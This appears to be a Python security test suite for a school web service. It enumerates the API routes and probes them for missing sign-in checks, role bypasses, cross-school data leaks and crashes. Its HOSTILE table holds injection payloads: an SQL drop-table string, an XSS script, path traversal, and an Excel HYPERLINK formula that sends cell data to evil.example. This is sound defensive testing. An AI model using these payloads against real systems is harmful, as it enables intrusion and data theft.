"""The attack test of module 14 (task 14.3, first round, PDF 9.6): every call of every module that is in this copy, with all methods, found by itself in the app.

Each call is made by nobody, by the people of one school, by everybody who has the wrong role, and by UAvatar's admin: with the ids of ANOTHER school, with ids that do
not exist, with the ids of somebody else in the own school, and with broken, empty, huge and hostile input: SQL, a script, a formula for Excel, a path, a NUL byte,
tricks of Unicode. What it looks for:

  mistake    the service answered 500: hostile input broke it
  open       a call answered without a sign-in, though it does not say x-open
  role       somebody without the right role was not refused with 403
  leak       an answer holds an id, U Avatar ID, e-mail or name of the other school; or a U Avatar ID or e-mail of a student for whom the reader has no right
             (another student, somebody else's parent, UAvatar itself)
  wall       a row of the other school changed while only the first school's people called
  hidden     a call that the service's own description does not name, so that nobody would try it
  html       an answer that a browser would run as a page (text/html), with input in it
  slow       a call took more than SLOW seconds, three times in a row
  huge       a body of more than 1 MB was not refused at the door

Only the service in this copy is attacked, in the test database. Module 1 is never reached, also when it runs on this PC: its answers come from stand-ins (alone()). A module that comes later is attacked without a change here.
`python -m school test safety` runs the quick round; SCHOOL_ATTACK=full runs every person with every hostile value,
SCHOOL_ATTACK_ONLY=um,library only the calls of these modules: the full round of all of them takes longer than anybody waits.
"""
from __future__ import annotations

import importlib
import json
import os
import re
import tempfile
import threading
import time
import uuid
from contextlib import contextmanager
from dataclasses import dataclass, field
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any
from urllib.parse import quote

import psycopg
from fastapi.testclient import TestClient
from starlette.routing import WebSocketRoute
from starlette.websockets import WebSocketDisconnect

from school import db
from school.app import names
from school.limits import MOST_BYTES
from school.people import Person, by_email

ZERO = str(uuid.UUID(int=0))
SLOW = 15.0  # a full PC with several sessions needs 5 to 10 seconds for a call that is quick alone
HOSTILE = {
    "sql": "x'); drop table core.person; --",
    "sql_or": "' or '1'='1' --",
    "script": "<script>alert(1)</script><img src=x onerror=alert(1)>",
    "formula": '=HYPERLINK("http://evil.example/?"&A1,"open")',
    "path": "../../../../../Windows/win.ini",
    "nul": "a\x00b",
    "unicode": "\u202eevil\u200b\ufeff\U0001f600\uff21\u0301",
    "empty": "",
    "spaces": "   ",
}
QUICK = ("sql", "script", "nul", "unicode", "path", "formula")
OWN_QUICK = ("nul", "sql", "script")  # the quick round sends these with the caller's own ids; the full round every value
LONG = "x" * 300_000  # below the 1 MB of a call, far above every sensible field
PEOPLE_QUICK = ("student1@haifa", "teacher@haifa", "parent@haifa", "admin@haifa")
PEOPLE_FULL = PEOPLE_QUICK + ("teacher2@haifa", "principal@haifa", "trustee@haifa", "student12@haifa")
UAVATAR = "platform@uavatar"
WRONG_ROLE = ("student1@haifa", "teacher2@haifa", "parent@haifa", "trustee@haifa", "admin@haifa", UAVATAR)  # one of every role, tried at every call that he may not use
SEES_NO_STUDENT = ("student1@haifa", "parent@haifa", "trustee@haifa", UAVATAR)  # except himself and his own children


def full() -> bool:
    return os.environ.get("SCHOOL_ATTACK", "") == "full"


def only() -> set[str]:
    return set(filter(None, re.split(r"[\s,]+", os.environ.get("SCHOOL_ATTACK_ONLY", ""))))


@dataclass(frozen=True)
class Finding:
    kind: str  # mistake, open, role, leak, wall, hidden, html, slow, huge
    module: str
    call: str  # "POST /pattern/notices"
    who: str
    how: str  # which input: "other school's ids", "hostile sql", ...
    said: str = ""  # the first words of the answer

    @property
    def key(self) -> tuple[str, str]:
        return (self.kind, self.call)


@dataclass
class Other:
    """What belongs to the other school: the ids to send, and what must never come back."""
    school_id: str
    ids: dict[str, list[str]] = field(default_factory=dict)  # table -> ids
    marks: set[str] = field(default_factory=set)


def other_school(name: str = "bergen") -> Other:
    """Read with the owner's connection: every id, U Avatar ID and e-mail of that school."""
    with db.pool().connection() as c:
        school = c.execute("select id::text as id, uid, name from core.school where name ilike %s", (f"{name}%",)).fetchone()
        o = Other(school["id"], marks={school["id"], school["uid"], school["name"], f"@{name}.example"})
        for t in tables_with_school(c):
            rows = c.execute(f"select * from {t} where school_id = %s limit 20", (school["id"],)).fetchall()  # noqa: S608 - names from the catalogue
            o.ids[t] = [str(r["id"]) for r in rows if "id" in r]
            for r in rows:
                o.marks |= {str(v) for k, v in r.items() if v and (k == "id" or k == "uid" or k == "email" or k.endswith("_id")) and k != "school_id" and len(str(v)) >= 8}
                o.marks |= {str(v) for k, v in r.items() if k == "id" and v}
    o.marks.discard("")
    return o


def for_whom(o: Other, who: str) -> Other:
    """The same ids in another order: first rows of somebody else in his own school (a door that must stay shut), then his own (only these reach what lies behind the rights)."""
    me = by_email(f"{who}.example")
    if not me or not o.ids:
        return o
    out = Other(o.school_id, marks=o.marks)
    with db.pool().connection() as c:
        for t, ids in o.ids.items():
            if not ids:
                continue
            about = {str(r["id"]) for r in c.execute(f"select id from {t} x where school_id = %s and strpos(x::text, %s) > 0 limit 20", (o.school_id, me.id)).fetchall()}  # noqa: S608
            other = [i for i in ids if i not in about]
            if t == "core.person":
                other = [str(r["id"]) for r in c.execute("select id from core.person where school_id = %s and kind = 'student' and id <> %s order by id desc limit 5", (o.school_id, me.id)).fetchall()]
            out.ids[t] = [*other[:1], *sorted(about)[:1], *other[1:]] or ids
    return out


def students(who: str) -> set[str]:
    """U Avatar ID and e-mail of every student of both schools whom this person has no right to see."""
    me = by_email(f"{who}.example")
    with db.pool().connection() as c:
        mine = {me.id} | {str(r["student_id"]) for r in c.execute("select student_id from core.guardian_of where guardian_id = %s", (me.id,)).fetchall()}
        rows = c.execute("select id::text as id, uid, email from core.person where kind = 'student'").fetchall()
    return {v for r in rows if r["id"] not in mine for v in (r["uid"], r["email"]) if v}


def tables_with_school(c: psycopg.Connection) -> list[str]:
    return [r["t"] for r in c.execute("""select table_schema || '.' || table_name as t from information_schema.columns
                                          where column_name = 'school_id' and table_schema not in ('pg_catalog', 'information_schema') order by 1""").fetchall()]


def fingerprint(school_id: str) -> dict[str, str]:
    """A hash of every row of one school, table by table: a change anywhere shows."""
    with db.pool().connection() as c:
        return {t: c.execute(f"select count(*)::text || ':' || coalesce(md5(string_agg(x::text, '|' order by x::text)), '') as h from {t} x where school_id = %s",  # noqa: S608
                             (school_id,)).fetchone()["h"] for t in tables_with_school(c)}


# ---- the calls

@dataclass
class Call:
    method: str
    path: str
    module: str
    open: bool
    op: dict
    roles: frozenset[str] | None = None  # who may (people.need), read from the call itself; None: everybody who signed in, or the call asks in its own way
    most: int = MOST_BYTES  # how many bytes it takes: more only where the call says so itself (limits.takes_files)

    @property
    def name(self) -> str:
        return f"{self.method} {self.path}"


def calls(client: TestClient) -> tuple[list[Call], list[Call], list[str]]:
    """Every call of every module: from the service's own description (/openapi.json is there in practice mode), and from the modules themselves with the roles that each call
    asks for. Second: the calls that the description hides. Third: the addresses of the WebSockets."""
    own: dict[tuple[str, str], tuple[frozenset[str] | None, int]] = {}
    sockets = []
    for name in names():
        for path, route in _routes(importlib.import_module(f"school.modules.{name}.api").router, f"/{name}"):
            if isinstance(route, WebSocketRoute):
                sockets.append(path)
            for method in getattr(route, "methods", None) or ():
                if method not in ("HEAD", "OPTIONS"):
                    own[method, _plain(path)] = _roles(getattr(route, "dependant", None)), getattr(getattr(route, "endpoint", None), "most_bytes", MOST_BYTES)
    found = []
    for path, methods in client.get("/openapi.json").json()["paths"].items():
        for method, op in methods.items():
            if method in ("get", "post", "put", "patch", "delete"):
                found.append(Call(method.upper(), path, path.split("/")[1], bool(op.get("x-open")) or path == "/health", op, *own.pop((method.upper(), _plain(path)), (None, MOST_BYTES))))
    seen = {(c.method, _plain(c.path)) for c in found}
    return found, [Call(m, p, p.split("/")[1], False, {}, *says) for (m, p), says in own.items() if (m, _plain(p)) not in seen], sockets


def _routes(router, front: str):
    """The routes of a router with their whole address, also those of a router inside it."""
    for route in router.routes:
        if inner := getattr(route, "original_router", None):
            yield from _routes(inner, front + route.include_context.prefix)
        else:
            yield front + route.path, route


@contextmanager
def alone():
    """Nobody outside is asked while the attack runs: the studio takes its stand-in, and where module 1 would be, a small program of this test says "not here" at once."""
    class NotHere(BaseHTTPRequestHandler):
        def answer(self) -> None:
            self.send_response(503)
            self.send_header("Content-Length", "0")
            self.end_headers()

        do_GET = do_POST = do_PUT = do_PATCH = do_DELETE = do_HEAD = answer  # noqa: N815 - the names that http.server wants

        def log_message(self, *_) -> None:
            pass

    server = ThreadingHTTPServer(("127.0.0.1", 0), NotHere)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    here = f"http://127.0.0.1:{server.server_address[1]}"
    with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as empty:
        ours = {"CLASSROOM_TEACHER": "practice", "STUDIO_TRAINER": "stand-in", "TRAINER_URL": here, "TRAINER_ADDRESS": here, "TRAINER_PORT": str(server.server_address[1]), "UAVATAR_TRAINER_DATA": empty}
        before = {k: os.environ.get(k) for k in ours}
        os.environ.update(ours)
        try:
            yield
        finally:
            for k, v in before.items():
                os.environ.pop(k, None) if v is None else os.environ.__setitem__(k, v)
            server.shutdown()


def _plain(path: str) -> str:
    """The description writes {path} where the service writes {path:path}."""
    return re.sub(r":\w+}", "}", path)


PROGRAM = {"program"}  # no person at all: another program with a key (module 11). A person is refused with 401: his sign-in is no key
# Modules that ask in a function of their own, not with people.need: whom it lets through. Without a line here the attack still tries the call, but not "every wrong role".
OWN_WAY = {("licences", "admin"): {"platform_admin"}, ("people", "uavatar_admin"): {"platform_admin"}, ("studio", "maker.<locals>.allowed"): {"teacher", "platform_admin"},
           ("machines", "our_admin"): {"platform_admin"}, ("links", "program.<locals>.allowed"): PROGRAM,
           ("um", "admin"): {"platform_admin"}}


def _roles(dependant) -> frozenset[str] | None:
    """Whom this call lets through (people.need, or OWN_WAY); with two of them, who passes both."""
    found = None
    for d in getattr(dependant, "dependencies", ()):
        own = OWN_WAY.get((getattr(d.call, "__module__", "").split(".")[-2], getattr(d.call, "__qualname__", "")))
        for one in (getattr(d.call, "roles", None) or own and frozenset(own), _roles(d)):
            if one is not None:
                found = one if found is None else found & one
    return found


class Builder:
    """Values for every parameter and every field of a body, from the schema: ids of the other school, an id that does not exist, or a hostile text."""

    def __init__(self, spec: dict, other: Other, ids: str, text: str, pick: int = 0) -> None:
        self.spec, self.other, self.ids, self.text, self.pick = spec, other, ids, text, pick  # ids: "zero" (none exists) or "pool" (from the ids of `other`, the one with the number `pick`)
        self.sent: set[str] = set()

    def an_id(self, hint: str) -> str:
        if self.ids == "zero":
            return ZERO
        word = re.sub(r"[^a-z]", "", hint.lower()).rstrip("s")
        table = next((t for t in self.other.ids if self.other.ids[t] and t.split(".")[1].startswith(word[:5])), None) if word else None
        table = table or next((t for t in ("core.person", "core.session", "core.class", "core.lesson") if self.other.ids.get(t)), None)
        value = self.other.ids[table][self.pick % len(self.other.ids[table])] if table else ZERO
        self.sent.add(value)
        return value

    def resolve(self, schema: dict) -> dict:
        while "$ref" in schema:
            schema = self.spec["components"]["schemas"][schema["$ref"].split("/")[-1]]
        return schema

    def value(self, schema: dict, hint: str, depth: int = 0) -> Any:
        schema = self.resolve(schema)
        for one in ("anyOf", "oneOf", "allOf"):
            if one in schema:
                choices = [s for s in schema[one] if self.resolve(s).get("type") != "null"] or schema[one]
                return self.value(choices[0], hint, depth)
        kind = schema.get("type")
        if "enum" in schema:
            return schema["enum"][0] if self.text == "plain" else self.text_value(schema)
        if "const" in schema:
            return schema["const"]
        if kind == "object" or "properties" in schema:
            if depth > 4:
                return {}
            return {k: self.value(v, k, depth + 1) for k, v in schema.get("properties", {}).items()}
        if kind == "array":
            return [self.value(schema.get("items", {}), hint, depth + 1)]
        if kind == "integer":
            return {"plain": 1, "huge": 2**63}.get(self.text, -1)
        if kind == "number":
            return {"plain": 1.0, "huge": 1e308}.get(self.text, -1.5)
        if kind == "boolean":
            return True
        if schema.get("format") == "uuid":
            return self.an_id(hint)
        if schema.get("format") in ("date", "date-time"):
            return "2026-12-27" if self.text == "plain" else self.text_value(schema)
        return self.text_value(schema)

    def text_value(self, schema: dict) -> str:
        if self.text == "plain":
            return "Practice text"
        if self.text == "long":
            return LONG
        return HOSTILE.get(self.text, "Practice text")

    def request(self, call: Call) -> dict:
        path, query = call.path, {}
        for p in call.op.get("parameters", []):
            schema = self.resolve(p.get("schema", {}))
            v = self.value(schema, p["name"] if p["in"] != "path" else _before(call.path, p["name"]))
            if p["in"] == "path":
                path = path.replace("{%s}" % p["name"], quote(str(v), safe="") or "x")
            elif p["in"] == "query":
                query[p["name"]] = v if not isinstance(v, (dict, list)) else json.dumps(v)
        out: dict[str, Any] = {"params": query}
        body = call.op.get("requestBody", {}).get("content", {})
        if "application/json" in body:
            out["json"] = self.value(body["application/json"].get("schema", {}), "body")
        elif "multipart/form-data" in body:
            fields = self.value(body["multipart/form-data"].get("schema", {}), "form")
            files, data = {}, {}
            for k, v in (fields or {}).items():
                if isinstance(v, list) or k in ("file", "files", "picture", "pictures"):
                    name = {"path": "../../../evil.pdf", "script": "<script>x</script>.pdf", "nul": "a\x00.pdf"}.get(self.text, "practice.pdf")
                    files[k] = (name, b"%PDF-1.4 practice " + self.text.encode(), "application/pdf")
                else:
                    data[k] = str(v)
            out["files"], out["data"] = files or {"files": ("practice.txt", b"practice", "text/plain")}, data
        return {"path": path, **out}


def _before(path: str, name: str) -> str:
    """The word before {name} in the address names the table: /classroom/sessions/{id} -> sessions."""
    parts = path.split("/")
    i = next(n for n, part in enumerate(parts) if "{%s}" % name in part)  # also "{language}.xlsx"
    return parts[i - 1] if i > 0 else name


# ---- one run

@dataclass
class Report:
    findings: list[Finding] = field(default_factory=list)
    calls: int = 0
    seconds: float = 0.0
    routes: int = 0
    modules: set[str] = field(default_factory=set)
    sockets: list[str] = field(default_factory=list)
    own_way: list[str] = field(default_factory=list)  # calls whose roles the test cannot read
    slowest: dict[str, float] = field(default_factory=dict)
    answers: dict[int, int] = field(default_factory=dict)  # how many of each status: 200 and 404 show that the attack came behind the first door

    def add(self, f: Finding) -> None:
        if (f.kind, f.call) not in {(x.kind, x.call) for x in self.findings}:
            self.findings.append(f)


def _said(answer) -> str:
    try:
        return str(answer.json().get("code") or answer.json().get("say", ""))[:60]
    except Exception:  # noqa: BLE001
        return answer.text[:60]


def attempt(client: TestClient, report: Report, call: Call, who: str | None, how: str, b: Builder, marks: set[str] = frozenset(), refused: bool = False) -> None:
    """One call. `marks`: what must not stand in the answer. `refused`: this person has the wrong role, so only 403 is right."""
    person = who or "nobody"
    try:
        r = b.request(call)
    except Exception as e:  # noqa: BLE001 - a schema that this test does not understand yet
        report.add(Finding("untested", call.module, call.name, person, how, f"{type(e).__name__}: {e}"[:80]))
        return
    send = lambda: client.request(call.method, r["path"], params=r["params"], headers={"X-Stand-In": who} if who else {}, json=r.get("json"), files=r.get("files"), data=r.get("data"), timeout=30)
    started = time.monotonic()
    try:
        answer = send()
    except Exception as e:  # noqa: BLE001 - the address itself could not be sent: that is the client, not the service
        report.add(Finding("untested", call.module, call.name, person, how, f"{type(e).__name__}"[:80]))
        return
    took = time.monotonic() - started
    for _ in range(2 if took > SLOW else 0):  # a busy PC makes any call slow once: only what stays slow is a fault
        started = time.monotonic()
        send()
        took = min(took, time.monotonic() - started)
    report.calls += 1
    report.answers[answer.status_code] = report.answers.get(answer.status_code, 0) + 1
    report.slowest[call.name] = max(took, report.slowest.get(call.name, 0))
    finding = lambda kind, said: report.add(Finding(kind, call.module, call.name, person, how, said))
    if answer.status_code >= 500:
        finding("mistake", _said(answer))
    if who is None and not call.open and answer.status_code != 401 and not (answer.status_code in (404, 405) and _said(answer) == "no_call"):  # no such address: nothing was reached
        finding("open", f"{answer.status_code} {_said(answer)}")
    if refused and answer.status_code != 403 and answer.status_code < 500 and not (answer.status_code == 401 and call.roles == PROGRAM):
        finding("role", f"{answer.status_code} {_said(answer)}")
    kind = answer.headers.get("content-type", "")
    if "text/html" in kind:
        finding("html", kind)
    if took > SLOW:
        finding("slow", f"{took:.1f} s")
    if marks:
        body = answer.content.decode("utf-8", errors="replace")
        leaked = [m for m in marks - b.sent if m in body]
        if leaked:
            finding("leak", f"{answer.status_code}: {len(leaked)} marks, e.g. {leaked[0][:14]}")


def sockets_refuse(client: TestClient, report: Report, sockets: list[str], other: Other) -> None:
    """A WebSocket without a ticket, with a wrong one, and with the id of the other school: it closes before it says a word."""
    for path in sockets:
        for how, value in (("no ticket", ""), ("a wrong ticket", "x" * 40), ("hostile ticket", "%00%27%20or%201=1")):
            address = re.sub(r"{[^}]+}", next(iter(other.ids.get("core.session") or [ZERO])), path) + f"?ticket={value}"
            report.calls += 1
            try:
                with client.websocket_connect(address, headers={"X-Stand-In": "student1@haifa"}) as ws:
                    message = ws.receive()
                    if message.get("type") != "websocket.close":
                        report.add(Finding("open", path.split("/")[1], f"WEBSOCKET {path}", "student1@haifa", how, str(message)[:60]))
            except WebSocketDisconnect:
                pass  # refused: this is right


# ---- the run

def run(client: TestClient, heavy: bool | None = None) -> Report:
    with alone():
        return _run(client, full() if heavy is None else heavy)


def _run(client: TestClient, heavy: bool) -> Report:
    """The whole attack. The people of one school first, with a fingerprint of the other school around them; then UAvatar's admin.
    Hostile input goes with ids that do not exist, with the other school's ids, and with ids of the own school: only these reach the database behind the rights."""
    report, started = Report(), time.monotonic()
    spec = client.get("/openapi.json").json()
    found, hidden, sockets = calls(client)
    found = [c for c in found if not only() or c.module in only()]
    report.routes, report.modules, report.sockets = len(found), {c.module for c in found}, sockets
    report.own_way = [c.name for c in found if c.roles is None and not c.open]
    for call in hidden:
        report.add(Finding("hidden", call.module, call.name, "", "", "take include_in_schema=False away"))
    other, own = other_school("bergen"), other_school("haifa")
    # The fixed name of something public stands in both schools (the free practice book, "openstax-prealgebra"): it betrays nobody. A UUID or an address never is such a name.
    other.marks -= {m for m in other.marks & own.marks if not re.fullmatch(r"[0-9a-f-]{36}", m) and "@" not in m}
    texts = list(HOSTILE) + ["long", "huge"] if heavy else list(QUICK)
    people = PEOPLE_FULL if heavy else PEOPLE_QUICK
    person: dict[str, Person] = {who: by_email(f"{who}.example") for who in {*people, *WRONG_ROLE}}
    strangers = {who: students(who) for who in {*people, UAVATAR} & {*SEES_NO_STUDENT, "student12@haifa"}}
    may = lambda call, who: call.roles is None or bool(call.roles & person[who].roles)
    for i, call in enumerate(found):  # nobody, with input that looks right and with hostile input
        attempt(client, report, call, None, "plain input", Builder(spec, other, "pool", "plain"), other.marks)  # nobody may see anything of a school
        attempt(client, report, call, None, f"hostile {texts[i % len(texts)]}", Builder(spec, other, "zero", texts[i % len(texts)]), other.marks)
        if call.open and not heavy:  # a call for everybody (the sign-in) does not ask who it is: the quick round tries it as nobody only
            for text in OWN_QUICK:
                attempt(client, report, call, None, f"hostile {text}", Builder(spec, own, "pool", text), other.marks)
    sockets_refuse(client, report, sockets, other)
    before = fingerprint(other.school_id)
    for call in found:  # everybody with a wrong role: refused, whatever he sends
        for who in WRONG_ROLE:
            if not call.open and not may(call, who):
                attempt(client, report, call, who, "wrong role", Builder(spec, own, "pool", "plain"), other.marks if who != UAVATAR else set(), refused=True)
    for who in people:
        mine, marks = for_whom(own, who), other.marks | strangers.get(who, set())
        for i, call in enumerate(found):
            if not may(call, who) or call.open and not heavy:
                continue
            attempt(client, report, call, who, "other school's ids", Builder(spec, other, "pool", "plain"), marks)
            attempt(client, report, call, who, "ids of somebody else in the own school", Builder(spec, mine, "pool", "plain"), marks)
            attempt(client, report, call, who, f"hostile {texts[i % len(texts)]}", Builder(spec, other, "zero", texts[i % len(texts)]), marks)
            for n, text in enumerate(texts if heavy else OWN_QUICK[i % 2::2]):  # quick: with every other call a NUL byte and a script, with the rest SQL
                attempt(client, report, call, who, f"own ids, hostile {text}", Builder(spec, mine, "pool", text, pick=n + 1), marks)
                if heavy:
                    attempt(client, report, call, who, f"hostile {text}", Builder(spec, other, "zero", text), marks)
                    attempt(client, report, call, who, f"other school's ids, hostile {text}", Builder(spec, other, "pool", text), marks)
    after = fingerprint(other.school_id)
    for table in sorted(set(before) | set(after)):
        if before.get(table) != after.get(table):
            report.add(Finding("wall", table.split(".")[0], table, "the people of the first school", "all calls", "rows of the other school changed"))
    for i, call in enumerate(found):  # UAvatar's admin: hostile input must not break anything either, and no answer names a student
        if not may(call, UAVATAR) or call.open and not heavy:
            continue
        attempt(client, report, call, UAVATAR, "a school's ids", Builder(spec, own, "pool", "plain"), strangers[UAVATAR])
        for text in (texts if heavy else [texts[i % len(texts)]]):
            attempt(client, report, call, UAVATAR, f"hostile {text}", Builder(spec, other, "zero", text), strangers[UAVATAR])
            attempt(client, report, call, UAVATAR, f"a school's ids, hostile {text}", Builder(spec, own, "pool", text), strangers[UAVATAR])
    for call in found:  # a body larger than this call takes: refused at the door
        if "application/json" in call.op.get("requestBody", {}).get("content", {}):
            path = Builder(spec, other, "zero", "plain").request(call)["path"]
            answer = client.request(call.method, path, headers={"X-Stand-In": "admin@haifa", "Content-Type": "application/json"}, content=b'{"x": "' + b"x" * call.most + b'"}')
            report.calls += 1
            if answer.status_code != 413:
                report.add(Finding("mistake" if answer.status_code >= 500 else "huge", call.module, call.name, "admin@haifa", f"a body of more than {call.most // 2**20} MB", f"{answer.status_code}"))
    report.seconds = time.monotonic() - started
    return report


def text(report: Report) -> str:
    lines = [f"{report.routes} calls of {len(report.modules)} parts ({', '.join(sorted(report.modules))}), {len(report.sockets)} WebSockets, {report.calls} attempts in {report.seconds:.0f} s"] if report.calls else []
    if report.calls:
        lines.append("  answers: " + ", ".join(f"{code}: {n}" for code, n in sorted(report.answers.items())))
        lines.append("  the slowest: " + ", ".join(f"{name} {s:.1f} s" for name, s in sorted(report.slowest.items(), key=lambda x: -x[1])[:5]))
        lines.append("  roles not read: " + (", ".join(report.own_way) or "none"))
    for f in sorted(report.findings, key=lambda f: (f.module, f.kind, f.call)):
        lines.append(f"  {f.kind:9} {f.call:55} {f.who:16} {f.how:40} {f.said}")
    return "\n".join(lines)
